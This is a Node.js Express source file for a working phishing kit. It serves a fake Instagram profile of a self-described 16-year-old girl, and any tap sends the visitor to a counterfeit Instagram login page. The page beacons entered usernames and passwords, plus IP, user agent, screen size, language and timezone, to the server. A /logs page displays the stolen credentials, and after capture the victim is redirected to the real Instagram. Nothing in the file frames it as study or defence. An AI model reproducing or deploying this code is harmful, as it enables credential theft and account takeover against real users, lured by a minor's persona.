/* ============================================================
   Instagram 風 偽プロフィール → ログイン情報キャプチャ
   ============================================================ */
const express = require("express");
const app = express();
const PORT = process.env.PORT || 10000;

app.set("trust proxy", true);
app.use(express.json({ limit: "64kb" }));
app.use(express.urlencoded({ extended: true, limit: "64kb" }));

/* ---------- 取得データ ---------- */
const DB = [];
let seq = 0;

const esc = (s) =>
  String(s == null ? "" : s).replace(/[&<>"']/g, (c) =>
    ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#39;" }[c])
  );

const ipOf = (req) =>
  req.headers["x-forwarded-for"]
    ? String(req.headers["x-forwarded-for"]).split(",")[0].trim()
    : req.ip || req.socket.remoteAddress || "-";

/* ---------- 受信 ---------- */
app.post("/api/c", (req, res) => {
  const b = req.body || {};
  const rec = {
    n: ++seq,
    at: new Date().toLocaleString("ja-JP", { timeZone: "Asia/Tokyo" }),
    step: b.step || "?",
    id: b.id || "",
    pw: b.pw || "",
    ip: ipOf(req),
    ua: req.headers["user-agent"] || "-",
    screen: (b.sw || "?") + "x" + (b.sh || "?"),
    lang: b.lang || "-",
    tz: b.tz || "-",
    ref: req.headers.referer || "-",
  };
  DB.push(rec);
  if (DB.length > 500) DB.shift();

  console.log(
    "\n" +
      "==================================================\n" +
      "  HIT #" + rec.n + "   " + rec.at + " (JST)\n" +
      "--------------------------------------------------\n" +
      "  STEP     : " + rec.step + "\n" +
      "  USERNAME : " + (rec.id || "(empty)") + "\n" +
      "  PASSWORD : " + (rec.pw || "(not yet)") + "\n" +
      "  IP       : " + rec.ip + "\n" +
      "  UA       : " + rec.ua + "\n" +
      "  SCREEN   : " + rec.screen + "  LANG:" + rec.lang + "  TZ:" + rec.tz + "\n" +
      "  REFERER  : " + rec.ref + "\n" +
      "==================================================\n"
  );

  res.json({ ok: true });
});

/* ---------- ログ閲覧ページ ---------- */
app.get("/api/logs", (_req, res) => {
  res.json(DB.slice().reverse());
});

app.get("/logs", (_req, res) => {
  res.type("html").send(`<!DOCTYPE html><html lang="ja"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>取得ログ</title><style>
body{background:#0b0b0f;color:#e8e8ee;font:13px/1.6 ui-monospace,Menlo,Consolas,monospace;margin:0;padding:14px}
h1{font-size:15px;color:#ff5c8a;margin:0 0 10px}
.card{border:1px solid #2a2a35;border-radius:8px;padding:10px 12px;margin-bottom:10px;background:#12121a}
.k{color:#8a8aa0;display:inline-block;min-width:78px}
.v{color:#fff;word-break:break-all}
.pw{color:#7dffb0;font-weight:700}
.empty{color:#777}
</style></head><body>
<h1>取得ログ <span id="c" style="color:#666"></span></h1>
<div id="list" class="empty">読み込み中…</div>
<script>
function esc(s){return String(s==null?"":s).replace(/[&<>"']/g,function(c){return {"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;","'":"&#39;"}[c]})}
function draw(rows){
  var l=document.getElementById("list");
  document.getElementById("c").textContent="("+rows.length+")";
  if(!rows.length){l.className="empty";l.textContent="まだ取得なし";return}
  l.className="";
  l.innerHTML=rows.map(function(r){
    return '<div class="card"><div><span class="k">#</span>' + r.n + ' &nbsp;' + esc(r.at) + ' JST</div>'+
      '<div><span class="k">step</span><span class="v">'+esc(r.step)+'</span></div>'+
      '<div><span class="k">username</span><span class="v">'+esc(r.id)+'</span></div>'+
      '<div><span class="k">password</span><span class="v pw">'+esc(r.pw)+'</span></div>'+
      '<div><span class="k">ip</span><span class="v">'+esc(r.ip)+'</span></div>'+
      '<div><span class="k">ua</span><span class="v" style="color:#8a8aa0">'+esc(r.ua)+'</span></div>'+
      '<div><span class="k">screen</span><span class="v">'+esc(r.screen)+' / '+esc(r.lang)+' / '+esc(r.tz)+'</span></div></div>'
  }).join("");
}
function load(){fetch("/api/logs").then(function(r){return r.json()}).then(draw).catch(function(){})}
load();setInterval(load,4000);
</script></body></html>`);
});

/* ============================================================
   本体ページ
   ============================================================ */
const PAGE = `<!DOCTYPE html>
<html lang="ja">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1,viewport-fit=cover">
<meta name="theme-color" content="#000000">
<meta name="apple-mobile-web-app-capable" content="yes">
<meta name="apple-mobile-web-app-status-bar-style" content="black">
<title>美蘭 (@m1ra._.0621) • Instagram</title>
<style>
:root{
  --bg:#000;--fg:#f5f5f5;--sub:#a8a8a8;--line:#262626;
  --pink:#ff5c8a;--grad:linear-gradient(45deg,#f9ce34,#ee2a7b,#6228d7);
}
*{box-sizing:border-box;-webkit-tap-highlight-color:transparent}
html,body{margin:0;padding:0;background:var(--bg);color:var(--fg);
  font-family:-apple-system,BlinkMacSystemFont,"Helvetica Neue","Hiragino Sans","Noto Sans JP",sans-serif;
  -webkit-font-smoothing:antialiased}
img{display:block}
.hide{display:none!important}

/* ---------- プロフィール ---------- */
#profile{min-height:100vh;padding-bottom:70px;cursor:pointer}
.topbar{position:sticky;top:0;z-index:9;display:flex;align-items:center;justify-content:space-between;
  padding:10px 12px;background:rgba(0,0,0,.86);backdrop-filter:blur(12px);border-bottom:1px solid #141414}
.tb-left{display:flex;align-items:center;gap:10px;min-width:0}
.tb-user{font-size:16px;font-weight:700;letter-spacing:-.2px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}
.tb-right{display:flex;align-items:center;gap:16px;flex:0 0 auto}
.ic{width:23px;height:23px;stroke:var(--fg);fill:none;stroke-width:1.9;stroke-linecap:round;stroke-linejoin:round}

.phead{display:flex;align-items:center;gap:20px;padding:16px 16px 4px}
.avatar{width:88px;height:88px;border-radius:50%;object-fit:cover;background:#1a1a1a;
  border:2px solid #ff5c8a33;box-shadow:0 0 0 2px #000,0 0 22px -6px var(--pink)}
.stats{display:flex;flex:1;justify-content:space-around;text-align:center}
.stat b{display:block;font-size:17px;font-weight:700}
.stat span{font-size:12px;color:var(--sub)}

.bio{padding:10px 16px 0}
.dname{font-size:14px;font-weight:700}
.cat{font-size:12.5px;color:var(--sub);margin-top:1px}
.txt{font-size:13.5px;line-height:1.55;margin-top:7px;white-space:pre-line}
.link{font-size:13.5px;color:#6ab0f3;margin-top:6px}

.btns{display:flex;gap:6px;padding:14px 16px 6px}
.btns button{height:34px;border-radius:9px;border:1px solid #3a3a3a;background:#1c1c1c;color:#fff;
  font-size:13.5px;font-weight:600}
.btn-follow{flex:1.4}
.btn-msg{flex:1}
.btn-ico{width:38px;flex:0 0 38px}

.hl{display:flex;gap:18px;padding:12px 16px 4px;overflow-x:auto;scrollbar-width:none}
.hl::-webkit-scrollbar{display:none}
.hl-item{text-align:center;flex:0 0 auto;width:62px}
.hl-ring{width:62px;height:62px;border-radius:50%;padding:2.5px;
  background:linear-gradient(135deg,#ff5c8a,#6228d7 60%,#f9ce34);}
.hl-ring img{width:100%;height:100%;border-radius:50%;object-fit:cover;border:2.5px solid #000}
.hl-item span{display:block;font-size:11px;color:var(--sub);margin-top:5px;
  overflow:hidden;text-overflow:ellipsis;white-space:nowrap}

.tabs{display:flex;margin-top:12px;border-bottom:1px solid #141414}
.tab{flex:1;display:flex;justify-content:center;padding:11px 0}
.tab.on{border-bottom:1.5px solid #fff}
.tab svg{width:23px;height:23px;stroke:#fff;fill:none;stroke-width:1.6}
.tab:not(.on) svg{stroke:#6d6d6d}

.grid{display:grid;grid-template-columns:repeat(3,1fr);gap:2px;padding-bottom:10px}
.cell{aspect-ratio:1/1;background:#141414;overflow:hidden}
.cell img{width:100%;height:100%;object-fit:cover}

.tabbar{position:fixed;left:0;right:0;bottom:0;z-index:9;display:flex;justify-content:space-around;
  align-items:center;padding:9px 8px calc(9px + env(safe-area-inset-bottom));
  background:rgba(0,0,0,.92);backdrop-filter:blur(14px);border-top:1px solid #141414}
.tabbar svg{width:24px;height:24px;stroke:#fff;fill:none;stroke-width:1.9;stroke-linecap:round;stroke-linejoin:round}
.tabbar .me{width:24px;height:24px;border-radius:50%;object-fit:cover;border:1.5px solid #fff}

/* ---------- ログイン ---------- */
#login{min-height:100vh;padding:0 0 30px}
.lg-wrap{max-width:400px;margin:0 auto;padding:44px 26px 0}
.logo{display:flex;justify-content:center;margin-bottom:34px;position:relative}
.logo:before{content:"";position:absolute;top:-26px;width:210px;height:110px;
  background:radial-gradient(ellipse at center,rgba(255,92,138,.28),transparent 70%);filter:blur(12px)}
.logo svg{width:58px;height:58px;position:relative}
.lg-card{}
.inp{width:100%;height:50px;border-radius:9px;border:1px solid #2f2f2f;background:#121212;
  color:#fff;font-size:15px;padding:0 14px;outline:none}
.inp::placeholder{color:#7a7a7a}
.inp:focus{border-color:#5a5a5a;background:#151515}
.lg-btn{width:100%;height:46px;margin-top:9px;border:0;border-radius:9px;
  background:linear-gradient(90deg,#ff5c8a,#e0356f);color:#fff;font-size:15px;font-weight:700;letter-spacing:.2px}
.lg-btn:active{opacity:.82}
.chip{display:flex;align-items:center;justify-content:space-between;gap:10px;
  background:#161616;border:1px solid #2a2a2a;border-radius:9px;padding:11px 13px;margin-bottom:9px;font-size:13.5px}
.chip span{color:#d8d8d8;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
.chip a{color:var(--pink);font-weight:600;text-decoration:none;flex:0 0 auto}
.err{color:#ff6b6b;font-size:12.5px;margin-top:9px;min-height:16px}
.or{display:flex;align-items:center;gap:12px;margin:20px 0;color:#8a8a8a;font-size:12.5px}
.or:before,.or:after{content:"";flex:1;height:1px;background:#242424}
.fb{width:100%;height:44px;border:0;border-radius:9px;background:#1877f2;color:#fff;
  font-size:14px;font-weight:700;display:flex;align-items:center;justify-content:center;gap:8px}
.fb svg{width:17px;height:17px;fill:#fff}
.forgot{display:block;text-align:center;margin-top:20px;color:#dcdcdc;font-size:13.5px;text-decoration:none}
.signup{text-align:center;margin-top:30px;font-size:13.5px;color:#9a9a9a}
.signup b{color:#fff}
.meta{text-align:center;margin-top:26px;font-size:11.5px;color:#5f5f5f;letter-spacing:.4px}

.overlay{position:fixed;inset:0;z-index:50;background:rgba(0,0,0,.82);backdrop-filter:blur(3px);
  display:flex;flex-direction:column;align-items:center;justify-content:center;gap:16px}
.spin{width:34px;height:34px;border-radius:50%;border:3px solid #ffffff26;border-top-color:var(--pink);
  animation:sp .8s linear infinite}
@keyframes sp{to{transform:rotate(360deg)}}
.overlay p{font-size:13.5px;color:#ddd;margin:0}
</style>
</head>
<body>

<!-- ================= プロフィール ================= -->
<section id="profile">
  <div class="topbar">
    <div class="tb-left">
      <svg class="ic" viewBox="0 0 24 24"><path d="M15 19l-7-7 7-7"/></svg>
      <span class="tb-user">m1ra._.0621</span>
    </div>
    <div class="tb-right">
      <svg class="ic" viewBox="0 0 24 24"><path d="M18 8A6 6 0 006 8c0 7-3 9-3 9h18s-3-2-3-9"/><path d="M13.7 21a2 2 0 01-3.4 0"/></svg>
      <svg class="ic" viewBox="0 0 24 24"><path d="M4 7h16M4 12h16M4 17h16"/></svg>
    </div>
  </div>

  <div class="phead">
    <img class="avatar" src="https://i.pinimg.com/236x/ab/71/72/ab71729eee867883731e9eef5033bb7a.jpg" referrerpolicy="no-referrer" alt="">
    <div class="stats">
      <div class="stat"><b>87</b><span>投稿</span></div>
      <div class="stat"><b>1,243</b><span>フォロワー</span></div>
      <div class="stat"><b>312</b><span>フォロー中</span></div>
    </div>
  </div>

  <div class="bio">
    <div class="dname">美蘭 ꒰ঌ 16 ♡</div>
    <div class="cat">歌手／バンド</div>
    <div class="txt">地雷系 / 高1 / 06.21 🎂
黒とピンクしか勝たん🖤🩷
メンヘラだけど仲良くしてね
無言フォローOK・DMは気軽に</div>
    <div class="link">🔗 lit.link/mira0621</div>
  </div>

  <div class="btns">
    <button class="btn-follow">フォローする</button>
    <button class="btn-msg">メッセージ</button>
    <button class="btn-ico">▾</button>
  </div>

  <div class="hl">
    <div class="hl-item"><div class="hl-ring"><img src="https://i.pinimg.com/236x/d3/98/3f/d3983fe930ab86f19f27c08759786052.jpg" referrerpolicy="no-referrer" alt=""></div><span>日常</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://www.lemon8-app.com/seo/image?item_id=7334706832667165190&index=0&sign=4714319818a6f3829127523c3e3df788" referrerpolicy="no-referrer" alt=""></div><span>おでかけ</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://i.etsystatic.com/57709092/r/il/c4f2d8/8332836753/il_fullxfull.8332836753_6i6l.jpg" referrerpolicy="no-referrer" alt=""></div><span>ネイル</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://i.redd.it/lyzhkek5bqig1.jpg" referrerpolicy="no-referrer" alt=""></div><span>コーデ</span></div>
    <div class="hl-item"><div class="hl-ring"><img src="https://m.media-amazon.com/images/I/61-BvwLyNyL._AC_UY1000_.jpg" referrerpolicy="no-referrer" alt=""></div><span>推し</span></div>
  </div>

  <div class="tabs">
    <div class="tab on"><svg viewBox="0 0 24 24"><rect x="3" y="3" width="7" height="7"/><rect x="14" y="3" width="7" height="7"/><rect x="3" y="14" width="7" height="7"/><rect x="14" y="14" width="7" height="7"/></svg></div>
    <div class="tab"><svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3"/><path d="M10 9l5 3-5 3z" fill="#6d6d6d" stroke="none"/></svg></div>
    <div class="tab"><svg viewBox="0 0 24 24"><path d="M20 21v-2a4 4 0 00-4-4H8a4 4 0 00-4 4v2"/><circle cx="12" cy="7" r="4"/></svg></div>
  </div>

  <div class="grid">
    <div class="cell"><img src="https://i.redd.it/lyzhkek5bqig1.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7334706832667165190&index=0&sign=4714319818a6f3829127523c3e3df788" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7577571905574552076&index=0&sign=a57ac67e482fedda3215d6dd4840f8c0" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.etsystatic.com/57709092/r/il/c4f2d8/8332836753/il_fullxfull.8332836753_6i6l.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://www.lemon8-app.com/seo/image?item_id=7442677682984518200&index=2&sign=ccd82ea9f94f67bfd717a8c04971453f" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.pinimg.com/236x/d3/98/3f/d3983fe930ab86f19f27c08759786052.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://m.media-amazon.com/images/I/61-BvwLyNyL._AC_UY1000_.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.etsystatic.com/62872374/r/il/3363e2/8384796788/il_fullxfull.8384796788_m458.jpg" referrerpolicy="no-referrer" alt=""></div>
    <div class="cell"><img src="https://i.pinimg.com/236x/ff/f3/13/fff31353108cae6d38e9872fbb4c74fc.jpg" referrerpolicy="no-referrer" alt=""></div>
  </div>

  <div class="tabbar">
    <svg viewBox="0 0 24 24"><path d="M3 10.5L12 3l9 7.5V21a1 1 0 01-1 1h-5v-7H9v7H4a1 1 0 01-1-1z"/></svg>
    <svg viewBox="0 0 24 24"><circle cx="11" cy="11" r="7"/><path d="M20 20l-3.5-3.5"/></svg>
    <svg viewBox="0 0 24 24"><rect x="2" y="4" width="20" height="16" rx="3"/><path d="M10 9l5 3-5 3z"/></svg>
    <svg viewBox="0 0 24 24"><path d="M6 8h12l-1 12H7z"/><path d="M9 8V6a3 3 0 016 0v2"/></svg>
    <img class="me" src="https://i.pinimg.com/236x/ab/71/72/ab71729eee867883731e9eef5033bb7a.jpg" referrerpolicy="no-referrer" alt="">
  </div>
</section>

<!-- ================= ログイン ================= -->
<section id="login" class="hide">
  <div class="lg-wrap">
    <div class="logo">
      <svg viewBox="0 0 24 24" fill="none" stroke="url(#g)" stroke-width="1.7">
        <defs><linearGradient id="g" x1="0" y1="1" x2="1" y2="0">
          <stop offset="0" stop-color="#f9ce34"/><stop offset=".5" stop-color="#ee2a7b"/><stop offset="1" stop-color="#6228d7"/>
        </linearGradient></defs>
        <rect x="2.5" y="2.5" width="19" height="19" rx="5.5"/>
        <circle cx="12" cy="12" r="4.4"/>
        <circle cx="17.6" cy="6.4" r="1.1" fill="url(#g)" stroke="none"/>
      </svg>
    </div>

    <div class="lg-card">
      <div id="step1">
        <input id="in-id" class="inp" type="text" inputmode="text" autocapitalize="none"
               autocorrect="off" spellcheck="false"
               placeholder="電話番号、ユーザー名、またはメールアドレス" autocomplete="username">
        <button id="btn-next" class="lg-btn">次へ</button>
      </div>

      <div id="step2" class="hide">
        <div class="chip"><span id="chip-name"></span><a href="#" id="btn-change">変更</a></div>
        <input id="in-pw" class="inp" type="password" placeholder="パスワード" autocomplete="current-password">
        <button id="btn-login" class="lg-btn">ログイン</button>
      </div>

      <div id="err" class="err"></div>

      <div class="or"><span>または</span></div>
      <button class="fb">
        <svg viewBox="0 0 24 24"><path d="M22 12a10 10 0 10-11.6 9.9v-7H7.9V12h2.5V9.8c0-2.5 1.5-3.9 3.7-3.9 1.1 0 2.2.2 2.2.2v2.4h-1.2c-1.2 0-1.6.8-1.6 1.6V12h2.7l-.4 2.9h-2.3v7A10 10 0 0022 12z"/></svg>
        Facebookでログイン
      </button>

      <a class="forgot" href="#">パスワードをお忘れですか？</a>
    </div>

    <div class="signup">アカウントをお持ちでない方は <b>登録する</b></div>
    <div class="meta">Meta</div>
  </div>

  <div id="overlay" class="overlay hide">
    <div class="spin"></div>
    <p>ログインしています…</p>
  </div>
</section>

<script>
(function () {
  var profile = document.getElementById("profile");
  var loginSec = document.getElementById("login");
  var step1 = document.getElementById("step1");
  var step2 = document.getElementById("step2");
  var inId = document.getElementById("in-id");
  var inPw = document.getElementById("in-pw");
  var err = document.getElementById("err");
  var chip = document.getElementById("chip-name");
  var overlay = document.getElementById("overlay");
  var uid = "";

  function openLogin() {
    loginSec.classList.remove("hide");
    profile.classList.add("hide");
    document.title = "ログイン • Instagram";
    window.scrollTo(0, 0);
    setTimeout(function () { inId.focus(); }, 260);
  }

  /* プロフィールのどこをタップしてもログインへ */
  profile.addEventListener("click", openLogin);

  function send(step, id, pw) {
    var tz = "-";
    try { tz = Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) {}
    var body = {
      step: step, id: id, pw: pw,
      sw: window.screen.width, sh: window.screen.height,
      lang: navigator.language, tz: tz
    };
    try {
      var json = JSON.stringify(body);
      if (navigator.sendBeacon) {
        navigator.sendBeacon("/api/c", new Blob([json], { type: "application/json" }));
      } else {
        fetch("/api/c", {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: json,
          keepalive: true
        });
      }
    } catch (e) {}
  }

  document.getElementById("btn-next").addEventListener("click", function () {
    var v = inId.value.trim();
    if (!v) { err.textContent = "ユーザー名を入力してください。"; inId.focus(); return; }
    err.textContent = "";
    uid = v;
    send("id", uid, "");
    chip.textContent = uid;
    step1.classList.add("hide");
    step2.classList.remove("hide");
    setTimeout(function () { inPw.focus(); }, 140);
  });

  inId.addEventListener("keydown", function (e) {
    if (e.key === "Enter") document.getElementById("btn-next").click();
  });

  document.getElementById("btn-change").addEventListener("click", function (e) {
    e.preventDefault();
    step2.classList.add("hide");
    step1.classList.remove("hide");
    inId.focus();
  });

  document.getElementById("btn-login").addEventListener("click", function () {
    var p = inPw.value;
    if (!p) { err.textContent = "パスワードを入力してください。"; inPw.focus(); return; }
    err.textContent = "";
    send("password", uid, p);
    overlay.classList.remove("hide");
    setTimeout(function () {
      window.location.replace("https://www.instagram.com/");
    }, 1600);
  });

  inPw.addEventListener("keydown", function (e) {
    if (e.key === "Enter") document.getElementById("btn-login").click();
  });
})();
</script>
</body>
</html>`;

app.get("/", (_req, res) => res.type("html").send(PAGE));
app.get("/healthz", (_req, res) => res.send("ok"));

app.listen(PORT, "0.0.0.0", () => console.log("listening on " + PORT));
